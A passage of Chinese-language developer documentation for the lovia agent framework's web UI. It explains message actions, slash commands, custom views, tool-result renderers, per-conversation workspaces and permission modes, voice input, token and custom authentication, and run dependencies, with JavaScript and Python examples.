- `msg` 是冻结的快照：`sessionId`、`role`（`user` 或 `assistant`）、`text`（Markdown，即复制得到的
  内容）和 `ref`。
- `ref` 标识一条用户消息，形如 `"<run_id>:<n>"`；回复沿用它所回答的那条消息的 `ref`，所以
  `(sessionId, ref)` 就是你为某条消息保存数据时的键。它在刷新后不变，也绝不会指向别的消息：回退会
  让一条消息的 `ref` 永久作废，修改后的问题、重新生成的回答都会拿到新的 `ref`，旧评分不会落到新内容上。
- 服务端给消息命名之前，`ref` 为 `null`：运行结束时命名；运行失败或被停止的，在下次加载这个对话时
  命名（对话存储不保存 checkpoint 时，所有运行都是如此）。用 `when: (msg) => msg.ref !== null`
  可以让操作等到那时再出现；不需要 `ref` 的操作（引用、翻译）立即显示。
- 操作只显示在已经定稿的消息上：还在流式输出的回复、还在排队的消息都没有。
- `when` 和 `pressed` 在绘制消息底部时调用。它们依赖的状态变化后（保存了评分、为刚打开的对话取回了
  评分），调用 `lovia.refreshMessageActions()`。用同一个 `id` 再次注册会替换原来的操作；调用
  `registerMessageAction` 返回的函数会移除它，并恢复被它替换的那个操作。

完整示例见 `examples/35_web_feedback.py`：回答上的 👍 / 👎 由示例自己的路由存进 SQLite，另有报表
页面和一个"引用"操作。

### 命令

`registerCommand(name, command)` 给输入框加一个斜杠命令。以 `/name` 开头的消息由页面执行，不会发给模型；
`/` 菜单里命令排在技能前面。

```js
lovia.registerCommand('ticket', {
  description: '为这个对话创建工单',
  argument: '主题',
  when: () => lovia.state.sessionId !== null,
  async run({ args, sessionId }) {
    const res = await lovia.fetch('/tickets', {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ session_id: sessionId, subject: args }),
    });
    if (!res.ok) throw new Error('工单创建失败'); // 以 toast 显示
    lovia.toast('工单已创建');
  },
});
```

| `command` 字段 | 说明 |
| --- | --- |
| `description` | 一行说明，在菜单里显示在名字旁边 |
| `argument` | 名字后面要填的内容，是占位提示（如“主题”）。有它时，从菜单选中只会留下 `/name `，补完再发送；没有时，选中即执行，名字后面的文字留在输入框里；而名字后面还带着文字的消息不算命令，会照常发出 |
| `when()` | 现在是否提供这个命令；不写则始终提供 |
| `run({ args, sessionId })` | `args` 是名字后面的文字（已去掉首尾空白）；新对话里 `sessionId` 为 `null`。可以是 async；抛出的错误以 toast 显示 |

- `name` 只能是小写字母、数字和 `-`，并以字母开头。再次注册同名命令会替换原来的——内置命令也可以替换（`/review`、`/branch`，
  各自只在适用时出现）——`registerCommand`
  返回的函数会把之前的那个恢复回来。
- 需要对模型*说*点什么的命令调用 `lovia.send(text)`——`/review` 就只做了这件事，发的是它自带的提示词。
  需要预填输入框的命令调用 `lovia.setDraft(text)`。
- 命令和技能重名时命令优先：消息不会到达模型。不是命令的 `/name` 会原样发出，模型可能把它当作
  [技能名](skills.md#按名字调用-skill)。

### 视图

视图是你自己的页面，显示在主区域、替代聊天：仪表盘、配置表单、记录列表……注册它；带上 `nav`，
侧栏里就有一个指向它的链接：

```js
lovia.registerView('dashboard', {
  title: '仪表盘',
  nav: { icon: 'braces' },
  async render(el, ctx) {
    const res = await lovia.fetch('/acme/stats');
    el.replaceChildren(drawStats(await res.json(), { tab: ctx.path }));
    const off = lovia.on('theme', redrawCharts);
    return off; // 视图关闭或重新绘制前调用
  },
});
```

| `view` 字段 | 说明 |
| --- | --- |
| `title` | 视图打开时顶栏显示的标题 |
| `nav` | `{ icon, label }`，两项都可省略：在侧栏放一个指向该视图的链接，样式和内置导航项一样，排在内置项和模板 `sidebar_nav` 里的链接之后，按视图注册的先后排列。`label` 默认取 `title`。`icon` 是内置图标名或 SVG 标记，规则同[消息操作](#消息操作)；没有图标的项在侧栏收起时不显示。撤销注册时链接一并移除 |
| `render(el, ctx)` | 把视图画进 `el`，每次打开、子路径每次变化时调用。可以是 async，可以返回清理函数。`ctx.path` 是 `?view=<id>/<path>` 里 id 之后的部分（没有时为 `''`） |

不用 `nav` 时自己放链接：任何普通链接都能打开视图，比如放在 `sidebar_nav` block 里：

```html+jinja
{% block sidebar_nav %}
<a href="?view=dashboard">仪表盘</a>
{% endblock %}
```

- **视图盖在对话上面，而不是离开对话。** 对话仍是当前对话（`state.sessionId`），运行照常流式
  输出；视图的状态和对话一起放在 URL 里：`?session=…&view=dashboard`。
- **链接。** 普通点击指向 `?view=<id>[/<path>]` 的链接，就在原地打开视图；中键或 ⌘/Ctrl 点击
  会在新标签页打开，新页面启动后直接显示该视图。`?view=`（空值）回到对话。请写成上面的相对形式，
  这样部署在[路径前缀下](#部署在路径前缀下)也成立。消息里的链接不会被拦截：模型输出不能驱动导航。
- **回到对话。** 点击任意对话（包括当前对话）、开始新对话、`lovia.openChat`、`lovia.newChat`
  和 `lovia.closeView()` 都会关闭视图。`lovia.send` 不会：消息照常发到下面的对话。视图打开期间
  如果对话开始等用户（审批、提问），页面会提示。在手机上，打开视图或对话都会收起侧栏抽屉。
- **显示什么。** 顶栏保留，显示视图的标题和你在 `topbar_actions` 里放的内容；属于对话的部分会隐藏。
  视图画在 `[data-part="view"]` 里，可以给它加样式。`sidebar_nav` 里指向当前视图的链接带有
  `aria-current="page"`（按 id 比较，所以打开 `exec/perf` 时 `?view=exec` 仍显示选中）。
- **生命周期。** 每次绘制前先执行上一次的清理函数。`render` 抛错时视图里显示一条提示；异步
  `render` 完成时视图已被切走，就立即调用它返回的清理函数。用同一个 `id` 再次注册，正打开的视图
  会重新绘制；调用 `registerView` 返回的函数会移除它，正打开的视图随之换成被它替换的那个，没有则关闭。
  切换主题不会重新绘制视图（会丢掉表单输入和滚动位置），需要跟随
  主题时监听 `theme` 事件。
- `openView(target)` 遇到没有注册的 id 会抛错；链接指向这样的 id、或启动时 URL 里是这样的 id，
  则只显示一条提示。id 只能用 `a-z`、`0-9` 和 `-`，以 `lovia` 开头的留给 lovia 自己。

#### 用组件框架绘制

`render(el, ctx)` 交给你一个元素、收回一个清理函数，所以任何能挂载到元素上的库都可以用来画视图，
而且依然不需要构建。把库的 ES module 文件放进 `assets` 目录，在 `head` block 里用 import map
映射它们的模块名，然后在脚本里 import。以 Preact 和 [htm](https://github.com/developit/htm)
（在普通 JS 里写类似 JSX 的模板）为例：

```html+jinja
{% block head %}
<script type="importmap">
{ "imports": {
  "preact": "{{ url_for('ui-assets', path='vendor/preact.js').path }}",
  "preact/hooks": "{{ url_for('ui-assets', path='vendor/preact-hooks.js').path }}",
  "htm": "{{ url_for('ui-assets', path='vendor/htm.js').path }}",
  "htm/preact": "{{ url_for('ui-assets', path='vendor/htm-preact.js').path }}"
} }
</script>
{% endblock %}
```

```js
import { html, render as mount } from 'htm/preact';
import { useState } from 'preact/hooks';

function Stats({ stats }) {
  const [tab, setTab] = useState('day');
  return html`…`;
}

lovia.registerView('dashboard', {
  title: '仪表盘',
  async render(el) {
    const res = await lovia.fetch('/acme/stats');
    mount(html`<${Stats} stats=${await res.json()} />`, el);
    return () => mount(null, el); // 卸载：组件里的 effect 随之清理
  },
});
```

- `url_for('ui-assets', …)` 让这些 URL 在[路径前缀下](#部署在路径前缀下)也正确。
- 在 `render` 里加载数据再传下去：加载失败时视图照常显示提示，和不用框架时一样。
- 框架只管 `el`：页面其他部分通过 `window.lovia` 操作，不要渲染进 lovia 的元素里。
- Lit、Vue 的 `vue.esm-browser.prod.js` 用法相同。需要编译器的框架（Svelte、JSX）也可以用，
  只要你自己构建，再把产物列进 `scripts`。
- 视图可以用 Tailwind（或基于它的 shadcn/ui）写样式：lovia 的 `lv-` 类名和变量不会与它的工具类、
  主题变量撞名。不要引入它的全局重置 Preflight（会改掉整个页面的样式），需要时把重置限定在视图元素内。

[`examples/33_web_extensions.py`](../../examples/33_web_extensions.py) 的文档视图就是这样画的。

#### 配合打包工具

`ChatUI(scripts=[...])` 的条目可以是 URL，所以开发时可以指向 Vite 开发服务器，生产时指向构建产物：

```python
def ui(dev_server: str | None) -> ChatUI:
    if dev_server:  # Vite serves the source with HMR and injects the CSS
        return ChatUI(assets="ui", scripts=[f"{dev_server}/src/dev.ts"])
    return ChatUI(assets="ui", scripts=["dist/app.js"], styles=["dist/app.css"])
```

宿主页面是 lovia 的页面，而不是 Vite 的 `index.html`，因此 Vite 配置里要改三处，并多加一个文件：

```ts
// vite.config.ts
export default defineConfig(({ command }) => ({
  plugins: [react()],
  // Library mode leaves process.env.NODE_ENV for a consumer to replace;
  // here the browser is the consumer.
  define:
    command === 'build' ? { 'process.env.NODE_ENV': JSON.stringify('production') } : {},
  // No index.html to crawl: name the entry, or the first request fails
  // (504 Outdated Optimize Dep) while Vite re-bundles the dependencies.
  optimizeDeps: { entries: ['src/dev.ts'] },
  // Asset URLs must point back at Vite, not at the lovia page's origin.
  server: { port: 5173, strictPort: true, origin: 'http://localhost:5173' },
  build: {
    outDir: '../ui/dist',
    lib: { entry: 'src/main.tsx', formats: ['es'], fileName: () => 'app.js', cssFileName: 'app' },
  },
}));
```

```ts
// src/dev.ts: the dev entry. Vite's index.html would install React
// Refresh's preamble; here it must come before any component module.
import '@vitejs/plugin-react/preamble';
import './main';
```

- `vite build` 产出一个 ES 模块（外加它的 CSS），页面像导入其他脚本一样导入它；视图在
  `src/main.tsx` 里注册。
- 页面从另一个源（`localhost:5173`）导入开发入口。Vite 默认的 `server.cors` 允许 `localhost` 和
  `127.0.0.1` 上的页面；lovia 页面放在其他主机上时，要把它加进去。
- 加载超过 5 秒的脚本不再阻塞页面启动（见[扩展脚本](#扩展脚本)），所以开发时首次加载较慢，
  视图会晚一些注册。

[lovia-react](https://github.com/cymoo/lovia-react) 是完整的示例：用 Tailwind 和 shadcn/ui 写样式的
React 视图，以及一个从 Vite 加载它们的 `--dev` 参数。

## UI 组件

工具结果可以渲染成 UI（可排序的表格、指标卡片等），而不只是文本。工具返回
`ui_result(kind, props)`，前端由注册给该 `kind` 的渲染器把它画在工具卡片里；实时对话和重新
打开会话时都一样。

```python
from lovia import tool
from lovia.web import ui_result

@tool
def top_products(n: int = 10) -> str:
    """畅销商品，以表格形式展示给用户。"""
    rows = query_top_products(n)
    return ui_result("table", {"columns": ["sku", "units"], "rows": rows})
```

内置了三种 kind：`table`（上例，见[表格](web-ui.md#表格)）、`chart`（见[图表](web-ui.md#图表)），
以及在沙箱中运行的页面 `html`（见[页面](web-ui.md#页面)）。
上面表格里的数字直接来自查询，模型不需要把它们写出来。

这个信封就是工具的输出，所以模型同样能看到 props。如果调用参数本身就是要展示的数据（纯展示型
工具），就用 `from_args=True`（或某个字段名）代替 `props`，数据就不会再回传一遍。大块数据可以用
[`put_ui_data`](#大块数据) 挡在模型上下文之外。信封超过这次调用的输出上限（工具的
`max_output_chars`，否则是 Agent 的 `max_tool_output_chars`，默认 20 万字符）时不会被截断：
`ui_result` 抛出一个模型能看到的 `ToolError`，提示缩小结果或把大块数据交给 `put_ui_data`。
仍然被截断送达的信封（旧对话、MCP 服务器的结果）在卡片上显示为一条提示，原文在“查看原始数据”后面。

自定义的 kind（比如 `return ui_result("kpis", {"items": [...]})`）需要你写一个渲染器：一个通过
`ChatUI(scripts=[...])` 加载的 JS 模块：

```js
// ui/kpis.js
window.lovia.registerRenderer('kpis', {
  render(el, props, ctx) {
    for (const item of props.items) {
      const card = document.createElement('div');
      card.className = 'kpi';
      card.textContent = `${item.label}: ${item.value}`; // 不要用 innerHTML
      el.append(card);
    }
    // 可以返回一个清理函数（释放 observer、定时器、图表实例等）。
  },
});
```

```python
app = create_app(agent, ui=ChatUI(assets="ui", scripts=["kpis.js"]))
```

渲染器收到三个参数：要绘制的元素、props 和一个上下文：

| `ctx` 字段 | 说明 |
| --- | --- |
| `kind` | 正在绘制的 kind |
| `theme` / `lang` | `'light'` 或 `'dark'`；页面的语言代码（`'en'`、`'zh'`，或通过 [`messages`](#文案与语言) 添加的语言）。切换主题时，组件会先清理再重新渲染 |
| `basePath` | 挂载前缀，用于请求你自己的接口 |
| `sessionId` / `callId` | 组件所属的会话和工具调用 |
| `live` | 结果刚刚到达时为 `true`，重新打开聊天回放时为 `false`，可用于把开销大的操作推迟到用户点击之后 |
| `send(text)` | 以用户身份发送一条消息，例如"下钻 3 月"按钮。只在真实的点击或按键中生效，其他情况返回 `false` |

`render` 可以是 async 函数。渲染出错时卡片会提示，原始输出仍可通过卡片上的"查看原始数据"按钮
查看。某个 kind 还没有渲染器时先显示提示，等渲染器注册后自动补上，所以加载顺序无所谓。重复
注册同一个 kind 会替换原来的渲染器。

导出的 HTML 是不含脚本的独立文件，`render` 在那里用不上。可以再提供一个
`snapshot(props, ctx)`，把组件返回成静态 HTML（同步或 async 均可；`ctx` 相同，只是没有
`send`），导出时会对它做净化。没有 snapshot 的组件，导出时显示原始输出。内置表格会导出成
包含全部行的普通表格，图表导出成 SVG 图片。

```js
window.lovia.registerRenderer('kpis', {
  render(el, props, ctx) { /* … */ },
  snapshot(props) {
    const esc = (s) => String(s).replace(/[&<>"]/g, (c) => `&#${c.charCodeAt(0)};`);
    return props.items.map((i) => `<p><b>${esc(i.label)}</b>: ${esc(i.value)}</p>`).join('');
  },
});
```

!!! warning "props 不可信"
    props 可能来自模型、工具、MCP 服务器或远程内容。请用 `textContent` 输出（或用页面上的
    `DOMPurify` 过滤），不要当作 HTML 插入。

注册内置的 kind 会替换它：比如注册你自己的 `chart` 渲染器，就能换一个图表库来画图。
`examples/31_web_components.py` 把内置的 `table` 换成了自己的版本，给每一行加了一个"追问"
按钮，通过 `ctx.send` 发出后续问题。

### 大块数据

信封是模型上下文的一部分，每一轮都会带上。结果太大时（比如一万行的查询结果），可以把完整
props 随聊天存起来，信封里只放一份预览：

```python
from lovia import tool
from lovia.web import put_ui_data, ui_result

@tool
async def run_query(sql: str) -> str:
    """执行只读查询，并以表格展示结果。"""
    columns, rows = await db.fetch(sql)
    ref = await put_ui_data({"columns": columns, "rows": rows})
    preview = {"columns": columns, "rows": rows[:20], "row_count": len(rows)}
    return ui_result("table", preview, data=ref)
```

模型只看得到预览，所以要在预览里放上它谈论那些没看到的行时需要的信息，比如总行数或合计。
页面会通过 `GET /api/sessions/{id}/ui-data/{ref}` 取回完整 props（与其他 API 使用同样的
鉴权），再交给渲染器。内置的和你自己的 kind 都能这样用，渲染器无需任何改动；导出的 HTML
也会画出完整数据。

- 数据与所属聊天同生命周期：删除聊天时一并删除。数据不在了，卡片会先显示提示，再显示预览
  （预览为 `None` 时只显示提示）。
- 在 `lovia web` 之外运行时（比如脚本或评测），`put_ui_data` 返回 `None`，信封就只是预览。
  放在 `with keep_ui_data(store, session_id):` 里运行，它会像服务器那样把数据存进这个聊天：
  测试存储路径就靠它（见[测试 Web 应用](testing.md#测试-web-应用)）。
- 单份数据上限为 8 MiB 的 JSON。超出时抛出工具错误，模型可以据此缩小查询范围。

### 包装已有的渲染器

`window.lovia.getRenderer(kind)` 返回当前注册给 `kind` 的渲染器，即它的
`{ render, snapshot }`（没有则为 `undefined`），于是一个渲染器可以建立在另一个之上。内置渲染器
在你的脚本运行之前就已注册。例如，你自己定义的一个精简 kind 可以交给内置的 chart 来画，实时
对话和导出中都能显示：

```js
const chart = window.lovia.getRenderer('chart');
// {label, points: [[x, y], ...]} → 一个 ECharts option。
const option = (p) => ({
  title: { text: p.label },
  dataset: { source: p.points },
  xAxis: { type: 'category' },
  yAxis: {},
  series: [{ type: 'line' }],
});

window.lovia.registerRenderer('trend', {
  render: (el, props, ctx) => chart.render(el, option(props), ctx),
  snapshot: (props, ctx) => chart.snapshot(option(props), ctx),
});
```

拿到的是调用那一刻注册的渲染器，所以包装渲染器也可以替换它所包装的 kind（比如围绕内置的
`chart` 重新注册 `chart`），而不会调用到自己。

## 每个对话的目录和权限模式

传入 `WorkspaceSwitch` 后，每个对话在自己的目录里、按自己的权限模式工作：页面列出可选的目录，并在输入框里显示模式切换按钮；
每次运行都按对话的目录和模式重建 Agent 的工作区。

```python
from lovia.web import WorkspaceSwitch, create_app

app = create_app(agent, workspaces=WorkspaceSwitch())  # 任意目录，三种模式都可选
app = create_app(agent, workspaces=WorkspaceSwitch(roots=["/srv/repos"]))  # 只能是这些目录之下
app = create_app(agent, workspaces=WorkspaceSwitch(roots=None))  # 只用 Agent 自己的目录，只切模式
app = create_app(
    agent,
    workspaces=WorkspaceSwitch(modes=("readonly", "coding"), default_mode="coding"),
)  # 不提供“完全权限”
```

- `roots` 是对话可以工作的目录：`"any"`（默认）、一个列表（这些目录及其子目录），或 `None`（只有 Agent 自己的目录）。
  Agent 自己的目录始终允许。
- `modes` 是对话可选的模式，默认三种都有，必须包含 `"readonly"`。不希望使用者自己关掉审批时，去掉 `"trusted"`。对话保存的模式不在其中时，按它下方最宽的可用模式运行——
  只收紧，不放宽。
- `default_mode` 是页面给新对话预选的模式。从未选过模式的对话沿用 Agent 自带的 policy（自定义规则原样保留），只是换到对话的目录。
- `build(agent, root, mode)` 返回某个 Agent 的对话在某个目录和模式下的 `LocalWorkspace`。默认用 `Workspace.local` 的预设，沿用 Agent 工作区的
  `env`、`limits`、`executor`、`inherit_env` 和 shell 超时，但不带自定义 policy 的规则；要在切换后保留它们，就传入 `build`。
  `agent` 用来区分各个 Agent 自己的规则。
- `agent_for(agent, root)` 返回在 `root` 里工作时的 Agent，负责项目相关的其余部分，比如读该目录的 `AGENTS.md`
  作为指令、加载它的技能。每次运行都调用，在设置工作区之前（它设置的工作区会被替换），不做缓存。子代理任务的
  运行也会经过它，用的是子代理自己的名字：自克隆（不带目录的 `Subagents()`）是去掉 `Subagents`、`Memory`、`Scheduling` 插件的注册 Agent（子任务不安排定时运行，它的对话也不是用户记忆），名字是
  `<name>-sub`，所以按 `agent.name` 分支的钩子要单独为它做决定。
- `general` 是不属于任何项目的对话用的通用目录：始终在列表里、始终允许，第一次用到时才创建。`lovia web` 用的是
  `~/.lovia/workspace`。
- `remotes` 让对话可以在[另一台机器](workspace.md#远程工作区)上工作，和 `roots` 对应：`None`（默认）表示不行；
  一个"名字 → `RemoteHost`"的映射表示只能用这几台；`"any"` 表示服务端账号能连到的任何 SSH 主机和运行中的容器。

```python
from lovia.workspace import RemoteHost

app = create_app(agent, workspaces=WorkspaceSwitch(remotes={"box": RemoteHost.ssh("box")}))
```

远程对话的 `workspace_root` 写成 URL 的样子：声明过的主机是 `remote://box/srv/project`，`"any"` 之下是
`ssh://box/srv/project`、`docker://dev@api/app` 或 `docker+ssh://box/dev@api/app`（`box` 的 Docker 上的这个容器）。
各处都用这个字符串指代它：侧栏按它分组，
记住的授权也挂在它下面。它按对话模式对应的 policy 运行，在主机那一端执行。`agent_for` 拿到的是本机上的一个目录，
所以远程对话不调用它，而是调用 `agent_for_remote(agent, ref)`，`ref` 带有位置的 `host_name` 和 `root`；
如果你提供的 Agent 本身已经带着某个本地项目的指令或技能，就在这里去掉。`lovia web` 是这样做的，并换上主机上的
`AGENTS.md`：钩子本身什么都不读，只把 `instructions` 设成一个异步函数，由它在本次运行第一次渲染提示词时经
`ctx.workspace` 在主机上查找并读取（和本机对话在那里会加载的是[同一批文件](web-ui.md#项目指令)）。
文件面板读的也是主机上的文件：页面在同一条连接上另开一个只读 session；对话的附件则在每次运行前和每条消息发出时复制到主机上——不在根目录里，而是在一个只有该账号能进入的临时目录。
主机连不上时返回 502 `workspace_unreachable`，带附件的消息不会被去掉附件发出去。
工作区带有 shell `executor` 的 Agent 则完全不能开远程对话（409 `workspace_not_allowed`）：沙箱留在本机，
命令到了主机上就不受它约束了。把远程位置加进
列表（`POST /api/workspaces`）时会到主机上确认目录存在；直接在其中开对话则不会，目录不在的话会体现为运行的第一个错误。

`"any"` 等于服务端账号的全部触及范围（它的 SSH 密钥、它的 Docker），所以只适合只有所有者能用的服务。
`lovia web` 在对话可以选目录的地方都启用它，不看绑定地址：持有 token、能在这里跑 shell 的人本来就能执行
`ssh`。`--lock-workspace` 和 `--no-workspace` 会关闭它。

对话的目录在创建时确定（第一条消息的 `workspace_root`，不带则用 Agent 自己的目录），之后不再改变；每次运行前都按 `roots`
校验，服务端不再允许的目录会被拒绝（409 `workspace_not_allowed`），不会被换掉。文件面板和从它添加的工作区文件附件都在对话的目录里
（还没发送的草稿用 `?root=` 指明自己的目录）；上传的附件跟着对话存，和聊天记录放在一起。

对话的模式立即生效：进行中的运行从下一次工具调用起按新模式判定，对话的子任务也一起切换。运行开始时拿到的工具不变，
所以从只读开始的运行要到下次运行才有文件编辑和 shell；`build`
钩子按模式返回的配置不止策略不同时，也要到下次运行才生效。运行创建的子任务、派生对话和定时任务，都在这次运行的目录里、
按它当前的模式工作。不传 `workspaces=`（默认）时，所有对话都使用各自 Agent 的工作区；保存在其他目录的对话（之前的服务端启用过切换，或 Agent 的根目录换过）会被拒绝（`workspace_not_allowed`），不会在这里运行。早于目录绑定的旧对话返回
`workspace_root: null`。对话可以在其他目录工作时（`roots` 不为 `None`），在用 `POST /api/sessions/associate`
关联之前，给它发消息会被拒绝（409 `workspace_unassociated`），页面会先让用户选目录；没有客户端的运行（定时任务、子任务报告）
以及目录固定的服务端，仍在 Agent 自己的目录里运行它。请求和会话里的
`workspace_root`、`workspace_mode` 以及 `/api/workspaces` 列表见 [HTTP API](http-api.md)。

## 追问建议

内置建议器会在 Run 成功产出回答后单独调用一次模型；这次请求不会写入主对话的
Transcript，也不会延迟原回答。
建议器只会把最近一组用户问题和模型回答发给追问模型，过长内容会先截断。

```python
create_app(agent, followups=True, followup_model="<small-model>")
```

`create_app()` 默认关闭该功能，因为每次生成建议都可能增加一次模型调用。
`followup_model` 可改用比 Agent 主模型更便宜的模型；不设置时沿用 Agent 的模型。
`lovia web` CLI 默认开启，可在设置 → 助手里关闭，
也可以把[辅助任务角色](web-ui.md#模型配置与切换)指派给一个更便宜的模型。

如果建议来自 FAQ、向量库或自定义提示词，可以把异步函数直接传给 `followups`，
替换内置建议器：

```python
from lovia.web import FollowupRequest, create_app, generate_followups

async def pricing_only(request: FollowupRequest) -> list[str]:
    return await generate_followups(
        request, model="<model>", instructions="只提关于价格的问题。"
    )

create_app(agent, followups=pricing_only)
```

自定义建议器会收到 `FollowupRequest`，其中包含 `session_id`、Agent 的注册名称，以及由
Transcript 转换而来的聊天消息列表 `messages`。返回字符串序列即可；返回 `[]` 时不显示
建议。建议器抛出异常时，服务端会记录日志并返回空列表，不影响正常对话。

## 语音输入

!!! note "实验性"

    下面的路由和 Python 名字还可能调整（见[稳定性](stability.md#不作承诺)）。它在内置
    页面里的样子见 [Web UI](web-ui.md#语音输入)。

`transcribe` 把一段录音转成文字。客户端把 WAV 文件发到
[`POST /api/transcribe`](http-api.md#端点)，再把返回的文字放进输入框；服务端不保存录音，
转写服务的密钥也不会到浏览器。默认关闭：录音会上传给第三方并产生费用。

```python
from lovia.web import create_app
from lovia.web.transcribe import openai_transcriber

create_app(agent, transcribe=openai_transcriber(
    base_url="https://api.openai.com/v1",
    api_key=os.environ["OPENAI_API_KEY"],
    model="gpt-transcribe",
    language="zh",  # 可选；不填则由模型自动识别
))
```

`openai_transcriber` 适用于任何提供 OpenAI 兼容 `/audio/transcriptions` 的服务，也适用于
在别的路径上接收同样上传的服务：把 `base_url` 写成完整的接口地址
（`https://api.deepseek.com/v1/tools/asr`），服务不分模型时省略 `model`。
一句话里混说多种语言时请填 `language`：不填的话，有些 Whisper 模型会把内容翻译掉，
而不是照原样转写。

接别的引擎时传入自己的函数。它收到一个 `TranscriptionRequest`（`audio` 是 WAV 字节），
返回文字；抛出异常表示这段录音失败，客户端收到 502 `transcription_failed` 和你的报错。

```python
from lovia.web.transcribe import TranscriptionRequest

async def my_engine(request: TranscriptionRequest) -> str:
    return await recognise(request.audio)

create_app(agent, transcribe=my_engine)
```

`default_app` 没有 `transcribe` 参数：`lovia web` 读取 `config.json` 的 `voice` 段
（`connection` 填某个模型的 id，沿用它的地址和密钥；或者填 `base_url` 和 `api_key`；
另有 `model` 和 `language`）。

反向代理要放行这段录音：五分钟的语音约 10 MB，而 nginx 默认只收 1 MB，需要调大
`client_max_body_size`。

## 认证

`serve()` 绑定回环地址时默认不要求凭据。绑定非回环地址时，直接传入的 Agent 会自动获得
一个生成的 token，启动时打印一次，同时给出可直接打开的 `/?token=...` UI 链接；
而既未设置 `token` 也未设置 `auth` 的应用会被拒绝运行。因此，通过 `serve()` 启动的业务
API 不会在非回环地址上匿名开放。

绑定回环地址且没有 token 时，API 只应答本机自己的地址：`Host` 不是 `localhost`、
回环地址或 `*.localhost` 的请求会得到 403（`local_origin_required`）。
这样，把域名指向 `127.0.0.1` 的网页（DNS rebinding）就无法发起运行或读取文件。

转发公网 `Host` 的反向代理（Caddy 默认如此，nginx 配了 `proxy_set_header Host $host`
时也是）要和这种网页区分开，只需声明它转发时用的名字——域名或 IP 都行，可重复：

```python
serve(app, allowed_hosts=["chat.example.com"])   # 或：lovia web --allowed-host chat.example.com
```

这不是认证：凡是能以这个名字到达代理的人都能进来，所以登录要由代理来做。配了 `token`
或 `auth` 的应用完全不做这项检查。这个检查属于 `serve()`（以及 `lovia web`）：
你自己运行或挂载的无认证应用同样不受检查。

```python
serve(create_app(agent, token="s3cret"), host="0.0.0.0")   # 固定 token
serve(agent, host="0.0.0.0")                                # 自动生成并打印
```

token 会保护所有 API 路由。`/healthz`、`/api/docs`、
`/api/openapi.json`、UI 页面和静态资源默认不要求认证。`lovia web` 自己构建的 app 还会在
`/health` 上应答健康检查（`--app` 传入的 app 按原样提供）。客户端可以通过以下方式提交 token：

- **普通 API 请求和聊天 SSE**：发送 `Authorization: Bearer <token>`。聊天流由
  `fetch` 读取，可以携带请求头。
- **内置 UI**：将 token 保存到 cookie。`/api/events` 使用 `EventSource`，无法自定义
  请求头，因此会通过 cookie 认证；`<img>` 预览和下载链接也使用同一 cookie。UI 可从
  `/?token=...` 链接读取 token，也会在收到 401 后提示输入。

如需基于会话的认证、OAuth 或用户级身份，可以传入任意 FastAPI 依赖来替换内置检查；
保护范围仍是同一组路由：

```python
async def my_auth(request: Request) -> None:
    if not valid(request):
        raise HTTPException(status_code=401)

serve(create_app(agent, auth=my_auth), host="0.0.0.0")
```

它保护的范围和 token 完全相同，由此带来四点影响：

- **内置 UI 需要 cookie。** `EventSource`、`<img>` 预览和下载链接都无法携带自定义请求头，
  只读取 `Authorization` 的依赖会把它们挡在外面，因此还要接受你的会话 cookie。
- **自己添加的路由需要自己保护。** 挂载时加上 `dependencies=[Depends(my_auth)]`。
  UI 页面和 `/api/docs` 仍然公开；如需保护整个站点，请使用中间件或反向代理。
- **它在读取请求体之前运行**，被拒绝的请求不会读取请求体。依赖需要请求体时（例如验签），
  请使用 `await request.body()`，不要用 `request.stream()` 或 `Body()` 参数。
- **跨域前端使用 cookie 认证时**，需要允许携带凭据的 CORS，而 `cors_origins` 不会开启这一项
  （见下文）。

跨域场景下，请不要设置 `cors_origins`，自行添加中间件：

```python
from fastapi.middleware.cors import CORSMiddleware

app = create_app(agent, auth=my_auth)
app.add_middleware(
    CORSMiddleware,
    allow_origins=["https://chat.example.com"],
    allow_credentials=True,
    allow_methods=["*"],
    allow_headers=["*"],
)
```

如果前后端属于不同的站点（而不只是同一站点的不同子域名），cookie 必须设为
`SameSite=None`，此时需要自行防范 CSRF：取消运行、立即执行定时任务、上传文件等接口是
无请求体或 multipart 的 POST，属于不触发 CORS 预检的“简单请求”。内置 token cookie 使用
`SameSite=Strict`，不受影响。

**登录跳转。** 内置页面无法显示你的登录表单，需要告诉它登录页在哪里。设置
`ui=ChatUI(login_url="/login?next={next}")` 后，只要 API 请求被你的依赖以 401 拒绝，浏览器
就会跳转到该地址，其中 `{next}` 会替换为当前页面经过 URL 编码的路径（含查询参数）。未设置
`login_url` 时，页面只提示用户未登录。短时间内多个 401 只会触发一次处理；内置 token 校验
返回的 401（错误码 `server_token`）仍然弹出 token 输入框。

**退出登录。** 页面把界面状态存在浏览器里——未发送的草稿和附件、面板布局、偏好设置——
所用的 `localStorage` 和 `sessionStorage` key 都以 `lovia-` 开头。浏览器可能多人共用时，
让你自己的退出登录在离开页面前清掉它们：

```js
for (const store of [localStorage, sessionStorage])
  for (const key of Object.keys(store)) if (key.startsWith('lovia-')) store.removeItem(key);
```

`create_app()` 本身默认不启用认证；交给其他 ASGI 服务器运行时，请自行传入 `token` 或
`auth`。`serve()` 只检查由 `create_app()` 构建的应用；你自己的应用（例如挂载了
lovia 应用的那个）沿用自身的中间件，按原样运行。

## 运行依赖

工具常常需要知道是谁在提问，以及用户在页面上选了什么——比如输入框旁下拉框里选的知识库。
`create_app(run_deps=fn)` 用这两样东西为每次运行构造
[`RunContext.deps`](agents.md#注入应用依赖)：

```python
from dataclasses import dataclass

from fastapi import HTTPException, Request
from lovia import RunContext, tool
from lovia.web import RunTrigger, create_app


async def auth(request: Request) -> None:
    request.state.user = await users.from_session_cookie(request)  # 你的身份体系


@dataclass
class Deps:
    user: str
    kb: str


def run_deps(trigger: RunTrigger) -> Deps:
    user = trigger.request.state.user if trigger.request else "scheduler"
    kb = trigger.client_context.get("kb", "docs")
    if kb not in KNOWLEDGE_BASES:
        raise HTTPException(400, f"unknown knowledge base {kb!r}")
    return Deps(user=user, kb=kb)


@tool
async def search(ctx: RunContext[Deps], query: str) -> str:
    """在用户的知识库里搜索。"""
    return await KNOWLEDGE_BASES[ctx.deps.kb].search(query, user=ctx.deps.user)


app = create_app(agent, auth=auth, run_deps=run_deps)
```

页面这一侧由扩展脚本通过 `lovia.provideContext(key, fn)` 提供；每次发送消息（或新建定时任务）
时都会读取一次 `fn()`：

```js
const kb = document.getElementById('acme-kb'); // composer_actions block 里的 <select>
window.lovia.provideContext('kb', () => kb.value);
```

`run_deps` 每次运行调用一次，可以是同步或异步函数，返回值就是这次运行的 `ctx.deps`，自动
